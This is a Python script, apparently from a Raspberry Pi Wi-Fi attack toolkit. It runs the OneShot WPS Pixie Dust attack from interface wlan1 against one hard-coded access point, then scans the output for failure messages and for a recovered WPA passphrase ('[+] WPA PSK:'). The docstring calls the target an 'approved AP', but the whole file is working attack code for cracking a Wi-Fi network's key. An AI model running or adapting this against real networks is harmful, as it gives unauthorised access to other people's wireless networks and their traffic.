"""Capture the complete binary output for one approved AP on the Pi."""
import os
from pathlib import Path
import subprocess
import sys


def main():
    if os.geteuid() != 0 or not Path("/proc/device-tree/model").exists():
        raise SystemExit("Pi root only")
    os.umask(0o077)
    sys.path[:0] = ["/tmp/wifibox-oneshot-fix", "/home/sun/C"]
    from attack import oneshot_wps, orchestrator
    name = "wlan1"
    if not oneshot_wps.is_external(name):
        raise SystemExit("External wlan1 unavailable")
    proc = None
    subprocess.run(["systemctl", "stop", "wifibox"], check=True, timeout=25)
    try:
        orchestrator._nm_set_managed(name, False)
        cmd = [oneshot_wps.ONESHOT_BIN, "-i", name,
               "-b", "66:20:e1:98:98:fe", "-K", "-v",
               "--vuln-list", oneshot_wps.ONESHOT_VULN]
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, start_new_session=True)
        try:
            output, _ = proc.communicate(timeout=45)
            print("Binary exit:", proc.returncode, flush=True)
        except subprocess.TimeoutExpired:
            oneshot_wps._kill_group(proc)
            output, _ = proc.communicate(timeout=5)
            print("Binary exceeded 45 seconds", flush=True)
        Path("/tmp/wifibox-oneshot-fix/direct.log").write_bytes(output)
        text = output.decode(errors="replace")
        markers = ("NACK", "Pixiewps", "not found", "Not enough", "WPS-FAIL",
                   "Received WPS Message", "fault", "Error", "FAILURE", "error")
        for line in text.splitlines():
            if any(marker in line for marker in markers):
                print(line[:220], flush=True)
        print("Output bytes:", len(output), flush=True)
        print("Credential markers:", "[+] WPA PSK:" in text, flush=True)
    finally:
        if proc:
            oneshot_wps._kill_group(proc)
        orchestrator._nm_set_managed(name, True)
        subprocess.run(["systemctl", "start", "wifibox"], check=True, timeout=25)


if __name__ == "__main__":
    main()
